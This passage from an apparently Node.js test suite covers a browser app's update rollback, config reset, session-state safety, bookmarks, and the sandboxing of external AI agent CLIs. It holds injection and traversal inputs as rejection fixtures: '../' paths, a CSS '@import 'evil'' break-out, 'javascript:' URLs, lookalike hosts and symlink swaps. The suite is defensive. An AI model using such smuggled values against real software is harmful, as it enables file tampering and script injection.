  assert.equal(CUP.chooseCode({ ...base, current: cur("0.3.0", null, ["0.3.0"]) }).version, null, "marked bad");
  assert.equal(CUP.chooseCode({ ...base, current: cur("0.3.0"), bootState: { version: "0.3.0", attempts: 1 } }).bootState.attempts, 2, "second try is allowed");
  const stuck = CUP.chooseCode({ ...base, current: cur("0.4.0", "0.3.0"), bootState: { version: "0.4.0", attempts: 2 } });
  assert.deepEqual([stuck.version, stuck.current.badVersions, stuck.current.version], ["0.3.0", ["0.4.0"], "0.3.0"], "no ok after two tries: back to the previous");
  assert.equal(CUP.chooseCode({ ...base, current: cur("0.4.0", "0.3.0"), inspect: v => v === "0.4.0" ? { ok: false } : ok }).version, "0.3.0");
  assert.equal(CUP.chooseCode({ ...base, current: cur("0.4.0", null, ["0.4.0"]), bootState: { version: "0.4.0", attempts: 9 } }).version, null);
  assert.equal(CUP.chooseCode({ ...base, current: { version: "../../x", previous: 5, badVersions: "no" } }).version, null, "garbage is data, not a path");
  assert.deepEqual(CUP.rollback(cur("0.4.0", "0.3.0"), "0.4.0"), cur("0.3.0", null, ["0.4.0"]));
  assert.deepEqual(CUP.rollback(cur("0.3.0", null, []), "0.9.0"), cur("0.3.0", null, ["0.9.0"]), "marking a version that is not current keeps the current");
});
test("code update: the release asset addresses are collected by name only", () => {
  const UP = require("../src/main/updates.js"), json = { tag_name: "v0.3.0", html_url: "https://github.com/me/ownbrowse/releases/tag/v0.3.0", assets: [{ name: "code-manifest.json", browser_download_url: "https://x/m" }, { name: "ownbrowse-code-0.3.0.tar.gz", browser_download_url: "https://x/p" }, { name: "evil", browser_download_url: "https://x/e" }, { name: "SHA256SUMS.txt", browser_download_url: "y".repeat(500) }] };
  assert.deepEqual(UP.readRelease(json, "me/ownbrowse").assets, {});
  json.assets[0].name = PROTOCOL.manifestName(runtime.target);
  json.assets[1].name = PROTOCOL.packName("0.3.0", runtime.target);
  assert.ok(json.assets.every(a => !["code-manifest.json", "ownbrowse-code-0.3.0.tar.gz"].includes(a.name)));
  assert.deepEqual(UP.readRelease(json, "me/ownbrowse").assets, { manifest: "https://x/m", pack: "https://x/p" });
});

test("customization reset moves only the managed layer into a recoverable backup", t => {
  const fs = require("node:fs"), path = require("node:path"), os = require("node:os");
  const { resetCustomizations } = require("../src/main/resethost.js");
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "ownbrowse-reset-test-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const config = path.join(root, "config"), data = path.join(root, "profile");
  const defaults = path.join(__dirname, "../defaults");
  const write = (dir, name, value) => { const file = path.join(dir, name); fs.mkdirSync(path.dirname(file), { recursive: true }); fs.writeFileSync(file, value); };
  const read = (dir, name) => fs.readFileSync(path.join(dir, name), "utf8");
  const edits = ["settings.json", "style.css", "interface/local.html", "my-plugins/demo/plugin.json", "plugins/active/plugin.json", "logo.svg", "boosts.json"];
  const untouched = ["plugins.lock.json", "plugins/.removed/old/plugin.json", "unknown.css", "reference/example.txt"];
  for (const name of [...edits, ...untouched]) write(config, name, name);
  const profile = ["state.json", "history.jsonl", "bookmarks.json", "Login Data", "Cookies", "downloads/example", "boosts-approved.json", "terminals-approved.json", "agent.json", "seal-key"];
  for (const name of profile) write(data, name, name);

  const realLink = fs.linkSync;
  const link = t.mock.method(fs, "linkSync", (from, to) => {
    if (path.basename(to) === "keys.json") throw new Error("fixture write failure");
    return realLink(from, to);
  });
  const required = ["settings.json", "keys.json", "style.css"];
  assert.throws(() => resetCustomizations(config, data, defaults, required), /fixture write failure/);
  for (const name of edits) assert.equal(read(config, name), name);
  assert.ok(!fs.existsSync(path.join(config, "keys.json")));
  link.mock.restore();

  const settings = '{"check_updates":false,"theme":"light"}';
  write(config, "settings.json", settings);
  const backup = resetCustomizations(config, data, defaults, required);
  for (const name of edits) assert.equal(read(backup, name), name === "settings.json" ? settings : name);
  for (const name of required.filter(n => n !== "settings.json")) assert.equal(read(config, name), read(defaults, name));
  assert.deepEqual(JSON.parse(read(config, "settings.json")), { ...JSON.parse(read(defaults, "settings.json")), check_updates: false });
  for (const name of edits.filter(n => !required.includes(n))) assert.ok(!fs.existsSync(path.join(config, name)));
  for (const name of untouched) assert.equal(read(config, name), name);
  for (const name of profile) assert.equal(read(data, name), name);
});

test("customization reset preserves the removed plugin archive and refuses unmanaged entries before backup", t => {
  const fs = require("node:fs"), path = require("node:path"), os = require("node:os");
  const { resetCustomizations } = require("../src/main/resethost.js");
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "ownbrowse-reset-scope-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const config = path.join(root, "config"), data = path.join(root, "data");
  const defaults = path.join(__dirname, "../defaults");
  const required = ["settings.json", "keys.json", "style.css"];
  const settings = path.join(config, "settings.json"), target = path.join(data, "untouched.json");
  const archive = path.join(config, "plugins", ".removed"), mixed = path.join(config, "interface", ".removed");
  fs.mkdirSync(archive, { recursive: true });
  fs.mkdirSync(data);
  fs.writeFileSync(target, "synthetic");
  fs.writeFileSync(path.join(archive, "old"), "archived");
  fs.writeFileSync(path.join(config, "style.css"), "customized");
  const reset = () => resetCustomizations(config, data, defaults, required);
  function refuses() {
    assert.throws(reset);
    assert.deepEqual(fs.readdirSync(root).sort(), ["config", "data"]);
    assert.equal(fs.readFileSync(path.join(config, "style.css"), "utf8"), "customized");
    assert.equal(fs.readFileSync(target, "utf8"), "synthetic");
  }

  fs.symlinkSync(target, settings, "file");
  refuses();
  assert.equal(fs.readlinkSync(settings), target);
  fs.unlinkSync(settings);
  fs.mkdirSync(settings);
  refuses();
  assert.ok(fs.lstatSync(settings).isDirectory());
  fs.rmdirSync(settings);

  fs.mkdirSync(mixed, { recursive: true });
  fs.writeFileSync(path.join(config, "interface", "index.html"), "custom interface");
  refuses();
  assert.equal(fs.readFileSync(path.join(config, "interface", "index.html"), "utf8"), "custom interface");
  fs.rmdirSync(mixed);

  fs.symlinkSync(target, path.join(config, "plugins", "unmanaged"), "file");
  refuses();
  fs.unlinkSync(path.join(config, "plugins", "unmanaged"));
  fs.mkdirSync(path.join(config, "plugins", "active"));
  fs.writeFileSync(path.join(config, "plugins", "active", "plugin.json"), "active");
  const archiveBefore = fs.statSync(archive);
  const backup = reset();
  assert.equal(fs.readFileSync(path.join(archive, "old"), "utf8"), "archived");
  assert.equal(fs.statSync(archive).ino, archiveBefore.ino);
  assert.deepEqual(fs.readdirSync(path.join(config, "plugins")), [".removed"]);
  assert.deepEqual(fs.readdirSync(path.join(backup, "plugins")), ["active"]);
});

test("Copilot proposals allow only a single bounded customization, not network or agent settings", () => {
  const { proposal } = require("../src/main/copilot.js");
  const before = { "style.css": "/* personal */\n", "settings.json": JSON.stringify(require("../defaults/settings.json")), "keys.json": "{}" };
  const parse = (file, edit) => proposal(JSON.stringify({ file, edit }), before);
  assert.match(parse("style.css", { "--accent": "#123456" }).after, /--accent: #123456/);
  assert.equal(JSON.parse(parse("settings.json", { theme: "light" }).after).theme, "light");
  assert.equal(JSON.parse(parse("keys.json", { "Ctrl+T": "new-tab" }).after)["Ctrl+T"], "new-tab");
  for (const [file, edit] of [
    ["../style.css", { "--accent": "#123456" }],
    ["style.css", { "--accent": "url(https://example.com)" }],
    ["style.css", { "--accent": "red; } @import 'evil'" }],
    ["settings.json", { check_updates: false }],
    ["settings.json", { agent: "codex" }],
    ["settings.json", { theme: "invalid" }],
    ["keys.json", { "Ctrl+T": "shell" }],
    ["keys.json", { "Control+Alt+Shift+Escape": "new-tab" }],
  ]) assert.equal(parse(file, edit), null);
  assert.equal(proposal(" ".repeat(20000), before), null);
});

test("installer assets match the release tag, platform and packaging architecture", () => {
  const { installerName, installerAddress } = require("../src/main/updates.js");
  assert.equal(installerName("1.2.3", "darwin", "arm64"), "Ownbrowse-1.2.3-mac-arm64.dmg");
  assert.equal(installerName("1.2.3", "win32", "x64"), "Ownbrowse-1.2.3-win-x64.exe");
  assert.equal(installerName("1.2.3", "linux", "x64"), "Ownbrowse-1.2.3-linux-amd64.deb");
  assert.equal(installerName("1.2.3", "linux", "x64", true), "Ownbrowse-1.2.3-linux-x86_64.AppImage");
  assert.equal(installerName("../1.2.3", "linux", "x64"), null);
  assert.equal(installerName("1.2.3", "linux", "riscv64"), null);
  const page = "https://github.com/me/ownbrowse/releases/tag/v1.2.3";
  const name = "Ownbrowse-1.2.3-mac-arm64.dmg";
  const good = page.replace("/tag/", "/download/") + "/" + name;
  assert.equal(installerAddress(good, page, name), true);
  for (const bad of [good + "?x", good + "#x", good.replace("github.com", "a@github.com"), good.replace("v1.2.3", "v1.2.4"), good.replace("arm64", "x64"), good.replace("/download/", "/download/other/../")]) {
    assert.equal(installerAddress(bad, page, name), false, bad);
  }
});

test("session state: interrupted writes leave the last snapshot loadable", t => {
  const fs = require("node:fs"), path = require("node:path"), os = require("node:os");
  const { readSessionState, writeSessionState } = require("../src/main/sessionstate.js");
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "ownbrowse-state-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const file = path.join(dir, "state.json");
  const snapshot = id => ({ version: 2, activeSpace: id, spaces: [{ id, name: "Fixture", color: "#112233", pinnedTabs: [{ url: "https://example.test/pin" }], tabs: [{ url: "https://example.test/open", active: true }] }] });
  assert.equal(readSessionState(file).state, null);
  writeSessionState(file, snapshot(1));
  const original = fs.readFileSync(file);
  for (const method of ["writeFileSync", "renameSync"]) {
    const io = { ...fs, [method](...args) {
      if (method === "writeFileSync") fs.writeFileSync(args[0], "{", args[2]);
      throw new Error("injected " + method);
    } };
    assert.throws(() => writeSessionState(file, snapshot(2), io), /injected/);
    assert.deepStrictEqual(fs.readFileSync(file), original);
    assert.deepStrictEqual(fs.readdirSync(dir), ["state.json"]);
    assert.deepStrictEqual(readSessionState(file).state, cleanState(snapshot(1)));
  }
  writeSessionState(file, snapshot(2));
  assert.deepStrictEqual(readSessionState(file).state, cleanState(snapshot(2)));
});

test("session state: malformed and unsupported inputs survive a replacement and reload", t => {
  const fs = require("node:fs"), path = require("node:path"), os = require("node:os");
  const { readSessionState, writeSessionState } = require("../src/main/sessionstate.js");
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "ownbrowse-state-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const file = path.join(dir, "state.json");
  const replacement = { spaces: [{ id: 1, name: "Fixture", color: "#112233" }] };
  const invalidName = Buffer.from(JSON.stringify(replacement).replace("Fixture", "Fi\xffxture"), "latin1");
  assert.ok(cleanState(JSON.parse(invalidName.toString("utf8"))));
  for (const [raw, kind] of [[invalidName, "corrupt"], [Buffer.from([0x7b, 0xff]), "corrupt"], [Buffer.from("{}"), "corrupt"], [Buffer.from('{"version":99}'), "future-version"]]) {
    fs.writeFileSync(file, raw);
    assert.throws(() => readSessionState(file, { ...fs, writeFileSync() { throw new Error("injected backup failure"); } }), /injected backup failure/);
    assert.deepStrictEqual(fs.readFileSync(file), raw);
    const { state, backup } = readSessionState(file);
    assert.equal(state, null);
    assert.ok(backup.startsWith(file + "." + kind + "-"));
    writeSessionState(file, replacement);
    assert.deepStrictEqual(fs.readFileSync(backup), raw);
    assert.deepStrictEqual(readSessionState(file).state, cleanState(replacement));
  }
});

test("session state: a partial backup write leaves only the original snapshot", t => {
  const fs = require("node:fs"), path = require("node:path"), os = require("node:os");
  const { readSessionState } = require("../src/main/sessionstate.js");
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "ownbrowse-state-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const file = path.join(dir, "state.json"), raw = Buffer.from('{"spaces":[');
  fs.writeFileSync(file, raw);
  const io = { ...fs, writeFileSync(target, data, options) {
    fs.writeFileSync(target, data.subarray(0, 2), options);
    throw Object.assign(new Error("injected partial write"), { code: "ENOSPC" });
  } };
  assert.throws(() => readSessionState(file, io), { code: "ENOSPC" });
  assert.deepStrictEqual(fs.readFileSync(file), raw);
  assert.deepStrictEqual(fs.readdirSync(dir), ["state.json"]);
});

test("Windows terminal routes only the configured new-tab shortcut once", () => {
  const { terminalTabAction, dispatchTerminalTabKey } = require("../src/main/terminalkeys.js");
  const keys = require("../defaults/keys.json");
  const input = { type: "keyDown", control: true, key: "t" };
  const action = (patch = {}, bindings = keys, platform = "win32") =>
    terminalTabAction(platform, bindings, { ...input, ...patch });
  assert.equal(action(), "palette-new-tab");
  for (const patch of [{ type: "keyUp" }, { isComposing: true }, { shift: true }, { alt: true }, { meta: true },
    { control: false }, ...["r", "l", "d", "w", "f", "c"].map(key => ({ key }))]) {
    assert.equal(action(patch), undefined);
  }
  assert.equal(action({ isAutoRepeat: true }), "palette-new-tab"); // consume without dispatching again
  assert.equal(action({}, keys, "darwin"), undefined);
  assert.equal(action({}, keys, "linux"), undefined);
  assert.equal(action({}, {}), undefined);
  const remapped = { "Ctrl+T": "reload", "CmdOrCtrl+Shift+K": "new-tab" };
  assert.equal(action({}, remapped), undefined);
  assert.equal(action({ shift: true, key: "K" }, remapped), "new-tab");
  assert.equal(action({ control: false, meta: true }, { "Command+T": "new-tab" }), undefined);
  assert.equal(action({ alt: true, shift: true, key: "Escape" }, { "Ctrl+Alt+Shift+Esc": "new-tab" }), undefined);
  let opens = 0, consumed = 0;
  for (const patch of [{ key: "r" }, {}, { isAutoRepeat: true }, { type: "keyUp" }]) {
    dispatchTerminalTabKey("win32", keys, { preventDefault: () => consumed++ }, { ...input, ...patch },
      { "palette-new-tab": () => opens++ });
  }
  assert.equal(opens, 1);
  assert.equal(consumed, 2);
});

test("Copilot is opt-in and its headless command exposes only local file tools", () => {
  const A = require("../src/main/agent.js");
  assert.ok(A.AGENT_IDS.includes("copilot"));
  assert.ok(!A.AUTO_AGENT_IDS.includes("copilot"));
  const args = A.argvFor("copilot", "/fixture config");
  assert.ok(args.includes("--available-tools=view,edit,create,apply_patch,glob,grep"));
  assert.ok(args.includes("--allow-tool=read,write"));
  for (const arg of ["--disallow-temp-dir", "--disable-builtin-mcps", "--sync-session=off", "--no-ask-user"]) assert.ok(args.includes(arg), arg);
  assert.ok(!args.some(arg => /^--(allow-all|trust-folder)/.test(arg)));
  const env = A.copilotEnv({ copilot_allow_all: "true", GH_TOKEN: "fixture", HOME: "/fixture", COPILOT_HOME: "/cli-login" });
  assert.deepEqual(env, { HOME: "/fixture", COPILOT_HOME: "/cli-login", COPILOT_ALLOW_ALL: "false", COPILOT_ALLOW_PROCESS_SPAWN: "0", COPILOT_PLUGIN_DIR_ONLY: "true", COPILOT_AUTO_UPDATE: "false" });
});

test("bookmark sidebar moves mixed siblings and preserves v2 order on disk", () => {
  const folders = [{ id: "f1", name: "Parent", parent: "" }, { id: "f2", name: "Child", parent: "f1" }];
  const a = "https://a.test/", b = "https://b.test/";
  const items = [{ url: a, title: "A", t: 1 }, { url: b, title: "B", t: 2, folder: "f2" }];
  const move = (key, parent, before = null) => BM.moveEntry(folders, items, key, parent, before);
  const placed = move(b, "", "f1");
  const reordered = BM.moveEntry(placed.folders, placed.items, "f1", "", null);
  const reopened = cleanBookmarks(JSON.parse(JSON.stringify({ version: 2, ...reordered })));
  assert.deepEqual(BM.siblings(reopened.folders, reopened.items, "").map(x => x.id || x.url), [b, a, "f1"]);
  assert.equal(reopened.folders.find(f => f.id === "f2").parent, "f1");
  assert.deepEqual(cleanBookmarks({ version: 2, folders, items }), { folders, items });
  assert.equal(move("f1", "f2"), null);
  assert.equal(move("f1", "f1"), null);
  assert.equal(move(b, "f3"), null);
  assert.equal(move(a, "", "f2"), null);
  assert.equal(move(a, "", a), null);
  assert.deepEqual(BM.moveBookmark(reopened.folders, reopened.items, b, ""), reopened.items);
  assert.equal(move("https://external.test/", ""), null);
  assert.deepEqual(BM.moveEntry(reopened.folders, reopened.items, b, "f2", null).items.find(m => m.url === b),
    { url: b, title: "B", t: 2, folder: "f2", order: 0 });
});

test("bookmark appearance is optional v2 data and keeps import provenance and order", () => {
  const BM = require("../src/main/bookmarks.js");
  const url = "https://www.example.test/saved";
  const adopted = BM.fromPaths([], [{ url, title: url, t: 1, folder: "Imported / Nested", order: 3 }], true);
  const [root, nested] = adopted.folders;
  assert.equal(root.imported, true);
  assert.equal(nested.imported, true);
  assert.equal(BM.ensurePath([], "Imported").folders[0].imported, undefined);
  assert.equal(BM.fromPaths(BM.ensurePath([], "Imported").folders, [{ folder: "Imported" }], true).folders[0].imported, undefined);
  assert.equal(BM.bookmarkLabel(adopted.items[0]), "example.test");
  assert.equal(BM.bookmarkLabel({ url, title: "  A title  " }), "A title");
  assert.equal(BM.bookmarkLabel({ url, title: "example.test/path" }), "example.test");
  assert.equal(BM.editAppearance(adopted.items, url, "name", "<svg/>"), null);
  assert.equal(BM.editAppearance(adopted.items, url, "a".repeat(201), ""), null);
  assert.equal(BM.editAppearance(adopted.items, url, "a\nb", ""), null);
  assert.equal(BM.renameFolder(adopted.folders, nested.id, " "), null);
  assert.equal(BM.editAppearance(adopted.items, url + "missing", "Title", ""), null);
  const folders = BM.renameFolder(adopted.folders, nested.id, "Renamed");
  const items = BM.editAppearance(adopted.items, url, "My link", "star");
  assert.deepEqual(BM.cleanBookmarks({ version: 2, folders, items }), { folders, items });
  assert.deepEqual(folders[1], { ...nested, name: "Renamed" });
  assert.deepEqual(items[0], { ...adopted.items[0], title: "My link", customTitle: true, icon: "star" });
  const iconOnly = BM.editAppearance(adopted.items, url, null, "star")[0];
  assert.deepEqual(iconOnly, { ...adopted.items[0], icon: "star" });
  const literal = BM.editAppearance(items, url, "https://manual.test/a", "")[0];
  assert.equal(literal.icon, undefined);
  assert.equal(BM.bookmarkLabel(literal), "https://manual.test/a");
  assert.equal(BM.editAppearance(items, url, "", "")[0].customTitle, undefined);
  assert.equal(BM.cleanBookmarks({ version: 2, folders, items: [{ ...items[0], icon: "constructor" }] }).items[0].icon, undefined);
});

test("favorite favicon associations use exact web origins, not icon hosts or page paths", () => {
  const { siteOrigin } = require("../src/main/favicon.js");
  assert.equal(siteOrigin("http://example.test:8080/a?q=1"), "http://example.test:8080");
  assert.equal(siteOrigin("https://example.test/a"), "https://example.test");
  assert.equal(siteOrigin("file:///profile/icon.png"), "");
  assert.equal(siteOrigin("https://secret@example.test/a"), "");
});

test("page assistant accepts only bounded model decisions and ordinary same-origin reading URLs", () => {
  const { webUrl, readingLink, modelDecision } = require("../src/main/pageassistant.js");
  const origin = "https://example.test";
  assert.ok(readingLink(origin + "/en/docs/getting-started.html", origin, "Getting started"));
  for (const url of [
    "/account", "/docs/remove-account", "/docs/guide?q=signed", "/docs/guide#fragment",
    "/docs/file.zip", "/docs/%64elete", "/docs/view;delete", "/docs/admin/settings"
  ]) assert.ok(!readingLink(origin + url, origin), url);
  assert.ok(!readingLink(origin + "/docs/guide", origin, "Delete account"));
  assert.ok(!readingLink("https://example.test.evil.test/docs/guide", origin));
  assert.equal(webUrl("https://user:pass@example.test/docs/guide"), null);
  assert.equal(webUrl("javascript:alert(1)"), null);
  for (const output of [
    { answer: "", linkId: "1" }, { answer: "Hi", linkId: 1 }, { answer: "", linkId: 0 },
    { answer: "", linkId: 25 }, { answer: "", linkId: 1, url: origin }
  ]) assert.equal(modelDecision(output), null);
  assert.deepStrictEqual(modelDecision({ answer: "", linkId: 1 }), { answer: "", linkId: 1 });
  assert.deepStrictEqual(modelDecision({ answer: "<b>plain text</b>", linkId: 0 }), { answer: "<b>plain text</b>", linkId: 0 });
});

test("page agent shares discovery order and refuses unverified providers", { skip: process.platform === "win32" }, async t => {
  const fs = require("node:fs/promises"), os = require("node:os"), path = require("node:path");
  const { findAgent } = require("../src/main/agentdiscovery.js");
  const { pageCommand } = require("../src/main/pageagent.js");
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "ownbrowse-page-discovery-"));
  const oldPath = process.env.PATH;
  t.after(async () => { process.env.PATH = oldPath; await fs.rm(dir, { recursive: true, force: true }); });
  process.env.PATH = dir;
  for (const id of ["claude", "codex", "gemini", "copilot"]) await fs.writeFile(path.join(dir, id), "", { mode: 0o700 });
  assert.equal(findAgent("auto", false).agent, "claude");
  assert.equal(findAgent("auto", false).pathStr, path.join(dir, "claude"));
  assert.equal(findAgent("codex", false).agent, "codex");
  assert.equal(pageCommand(findAgent("gemini", false), "darwin").agent, "gemini");
  assert.deepEqual(pageCommand(findAgent("copilot", false), "darwin"), {
    agent: "copilot", cmd: path.join(dir, "copilot")
  });
});

test("page agent sends bounded context only to its approved text profile on stdin", async t => {
  const fs = require("node:fs/promises"), os = require("node:os"), path = require("node:path");
  const { setTimeout: delay } = require("node:timers/promises");
  const { pageCommand, PageAgentCompatibilityError, runPageAgent } = require("../src/main/pageagent.js");
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "ownbrowse-page-fixture-"));
  t.after(() => fs.rm(dir, { recursive: true, force: true }));
  const script = path.join(dir, "agent.cjs"), marker = path.join(dir, "started");
  const context = { question: "Synthetic question", mode: "navigate", text: "Untrusted @private.txt", selection: "Visible", links: [{ id: 2, label: "Guide", external: false }] };
  await fs.writeFile(script, `
    const assert = require("node:assert/strict"), fs = require("node:fs");
    const [mode, marker, ...args] = process.argv.slice(2);
    const flags = ["--safe-mode", "--restricted", "--tools", "", "--disallowedTools", "*",
      "--no-session-persistence", "--strict-mcp-config"];
    assert(flags.every(flag => args.includes(flag)));
    assert(!args.includes("--bare") && !args.some(arg => arg.includes("Synthetic question")));
    assert(!process.env.NODE_OPTIONS && !process.env.OWNBROWSE_UNRELATED_TEST_TOKEN);
    assert.deepEqual(fs.readdirSync("."), []);
    let data = "";
    process.stdin.setEncoding("utf8").on("data", chunk => data += chunk).on("end", () => {
      const content = data;
      assert(!content.includes("@"));
      assert.deepEqual(JSON.parse(content), ${JSON.stringify(context)});
      if (mode === "pause") { fs.writeFileSync(marker, String(process.pid)); setInterval(() => {}, 1000); return; }
      if (mode === "invalid") return process.stdout.write('{"answer":"partial"');
      process.stdout.write(JSON.stringify({ answer: "", linkId: 2 }));
    });
  `);
  const fixture = (mode = "normal") => {
    const profile = pageCommand({ agent: "claude", pathStr: process.execPath }, "darwin");
    return { ...profile, args: [script, mode, marker, ...profile.args] };
  };
  const env = { ...process.env, NODE_OPTIONS: "--invalid", OWNBROWSE_UNRELATED_TEST_TOKEN: "synthetic" };
  const answer = await runPageAgent(fixture(), context, AbortSignal.timeout(5000), env, async () => true);
  assert.deepStrictEqual(answer, { answer: "", linkId: 2 });
  await assert.rejects(runPageAgent(fixture(), context, AbortSignal.timeout(5000), env, async () => false), PageAgentCompatibilityError);
  await assert.rejects(runPageAgent(fixture("invalid"), context, AbortSignal.timeout(5000), env, async () => true), SyntaxError);

  const controller = new AbortController();
  const cancelled = assert.rejects(runPageAgent(fixture("pause"), context, controller.signal, env, async () => true), { name: "AbortError" });
  let pid;
  try {
    for (let i = 0; i < 100; ++i) {
      try { pid = Number(await fs.readFile(marker, "utf8")); break; } catch { await delay(20); }
    }
    assert(pid, "the fixture read stdin before Stop");
  } finally { controller.abort(); await cancelled; }
  assert.throws(() => process.kill(pid, 0), { code: "ESRCH" });
});

test("Gemini page mode keeps OAuth and teardown outside the CLI's ordinary home", async t => {
  const fs = require("node:fs/promises"), os = require("node:os"), path = require("node:path");
  const { pageCommand, PageAgentCompatibilityError, runPageAgent } = require("../src/main/pageagent.js");
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "ownbrowse-gemini-fixture-"));
  t.after(() => fs.rm(dir, { recursive: true, force: true }));
  await fs.mkdir(path.join(dir, ".gemini"));
  const oauth = path.join(dir, ".gemini", "oauth_creds.json");
  await fs.writeFile(oauth, "synthetic OAuth");
  const originalSettings = path.join(dir, ".gemini", "settings.json");
  await fs.writeFile(originalSettings, '{"security":{"auth":{"selectedType":"oauth-personal"}}}');
  const script = path.join(dir, "fake.cjs");
  await fs.writeFile(script, String.raw`
    const fs = require("node:fs"), path = require("node:path"), assert = require("node:assert/strict");
    const [oauth, toolSuccess, ...args] = process.argv.slice(2);
    assert.deepEqual(args, ["--prompt", "", "--skip-trust", "--approval-mode", "default", "--extensions", "none",
      "--admin-policy", "../deny.toml", "--output-format", "json"]);
    assert.equal(process.env.GOOGLE_APPLICATION_CREDENTIALS, oauth);
    assert.equal(process.env.NO_BROWSER, "true");
    assert.equal(fs.realpathSync(process.env.HOME), path.dirname(process.cwd()));
    assert.equal(process.env.HOME, process.env.GEMINI_CLI_HOME);
    assert.equal(process.env.GEMINI_API_KEY, undefined);
    assert.deepEqual(fs.readdirSync("."), [".env"]);
    assert.match(fs.readFileSync("../deny.toml", "utf8"), /toolName = "\*"[\s\S]+decision = "deny"/);
    const cfg = JSON.parse(fs.readFileSync("../.gemini/settings.json"));
    assert.deepEqual(cfg.tools.core, []);
    assert.equal(cfg.hooksConfig.enabled, false);
    assert.equal(cfg.experimental.enableAgents, false);
    assert.equal(cfg.security.auth.enforcedType, "oauth-personal");
    const input = fs.readFileSync(0, "utf8");
    assert(input.startsWith("Answer the user"));
    assert(!input.includes("@"));
    assert.equal(JSON.parse(input.split("\n\n").at(-1)).text, "/tools @oauth_creds.json");
    fs.writeFileSync("../.gemini/oauth_creds.json", "synthetic refresh");
    process.stdout.write(JSON.stringify({ response: '{"answer":"Read only","linkId":0}', stats: { tools: { totalSuccess: Number(toolSuccess) } } }));
  `);
  const profile = pageCommand({ agent: "gemini", pathStr: process.execPath }, "darwin");
  const command = { ...profile, args: [script, oauth, "0", ...profile.args] };
  const env = { ...process.env, HOME: dir, GEMINI_CLI_HOME: dir, GEMINI_API_KEY: "ignored-synthetic-key" };
  delete env.GEMINI_FORCE_ENCRYPTED_FILE_STORAGE;
  const input = { text: "/tools @oauth_creds.json" };
  let tempHome;
  const check = async (_command, _cwd, childEnv) => { tempHome = childEnv.HOME; return true; };
  assert.deepStrictEqual(await runPageAgent(command, input, AbortSignal.timeout(5000), env, check), { answer: "Read only", linkId: 0 });
  assert.equal(await fs.readFile(oauth, "utf8"), "synthetic OAuth");
  await assert.rejects(fs.access(tempHome), { code: "ENOENT" });
  await assert.rejects(runPageAgent({ ...command, args: [script, oauth, "1", ...profile.args] },
    input, AbortSignal.timeout(5000), env, check), /Invalid Gemini page response/);
  await assert.rejects(runPageAgent(command, input, AbortSignal.timeout(5000),
    { ...env, GEMINI_FORCE_ENCRYPTED_FILE_STORAGE: "true" }, check), PageAgentCompatibilityError);
  await fs.writeFile(originalSettings, '{"security":{"auth":{"selectedType":"gemini-api-key"}}}');
  await assert.rejects(runPageAgent(command, input, AbortSignal.timeout(5000), env, check), PageAgentCompatibilityError);
});

test("page agent preflight admits only the pinned personal profiles before sending stdin", {
  skip: !["darwin", "linux"].includes(process.platform)
}, async t => {
  const fs = require("node:fs/promises"), os = require("node:os"), path = require("node:path");
  const { findAgent } = require("../src/main/agentdiscovery.js");
  const { pageCommand, PageAgentCompatibilityError, runPageAgent } = require("../src/main/pageagent.js");
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "ownbrowse-page-preflight-"));
  t.after(() => fs.rm(dir, { recursive: true, force: true }));
  const bin = path.join(dir, "bin"), marker = path.join(dir, "sent"), shell = path.join(dir, "shell");
  const codex = path.join(bin, "codex"), claude = path.join(bin, "claude");
  await fs.mkdir(bin);
  await fs.symlink(process.execPath, path.join(bin, "node"));
  await fs.writeFile(shell, '#!/bin/sh\nprintf "%s\\n" "' + codex + '" "' + bin + '"\n', { mode: 0o700 });
  const original = { PATH: process.env.PATH, SHELL: process.env.SHELL };
  let discovered;
  try {
    process.env.PATH = dir;
    process.env.SHELL = shell;
    await fs.writeFile(codex, "", { mode: 0o700 });
    discovered = findAgent("codex", false);
    assert.deepEqual(discovered, { agent: "codex", pathStr: codex, loginPath: bin });
  } finally {
    for (const [key, value] of Object.entries(original)) {
      if (value === undefined) delete process.env[key];
      else process.env[key] = value;
    }
  }
  const env = { HOME: dir, CODEX_HOME: dir, PATH: dir, CLAUDE_CODE_OAUTH_TOKEN: "synthetic", ANTHROPIC_API_KEY: "synthetic",
    ANTHROPIC_PROFILE: "work", CODEX_API_KEY: "synthetic" };
  const input = { text: "SYNTHETIC_PAGE_CONTEXT" };
  const run = (command, signal = AbortSignal.timeout(5000)) => runPageAgent(command, input, signal, env);
  const program = (agent, scenario) => `#!/usr/bin/env node
    const assert = require("node:assert/strict"), fs = require("node:fs");
    const args = process.argv.slice(2);
    const scenario = ${JSON.stringify(scenario)};
    assert.equal(process.env.PATH, ${JSON.stringify(bin)});
    for (const key of ["CLAUDE_CODE_OAUTH_TOKEN","ANTHROPIC_API_KEY","ANTHROPIC_PROFILE","CODEX_API_KEY"]) {
      assert.equal(process.env[key], undefined);
    }
    if (args.includes("--version")) {
      const version = ${JSON.stringify(agent === "codex" ? "codex-cli 0.177.4" : "2.1.293 (Claude Code)")};
      console.log(scenario === "version" ? "unverified" : version);
    } else if (args.includes("auth")) {
      assert.deepEqual(args, ["--safe-mode", "--restricted", "auth", "status"]);
      console.log(JSON.stringify({ loggedIn: true, authMethod: scenario === "api" ? "apiKey" :
        scenario === "profile" ? "profile" : scenario === "token" ? "oauthToken" : "claude.ai",
        apiProvider: scenario === "gateway" ? "gateway" : "firstParty",
        subscriptionType: scenario === "team" ? "team" : "max" }));
    } else if (args.includes("app-server")) {
      assert(args.includes("--stdio") && args.includes("--strict-config"));
      const pins = {
        approval_policy: "never", sandbox_mode: null, default_permissions: "ownbrowse_page",
        permissions: { ownbrowse_page: { filesystem: { glob_scan_max_depth: null, ":root": "deny" },
          network: { enabled: false, domains: null } } },
        include_environment_context: false, model_provider: "openai", chatgpt_base_url: "https://chatgpt.com/backend-api/",
        openai_base_url: "https://chatgpt.com/backend-api/codex", cli_auth_credentials_store: "auto",
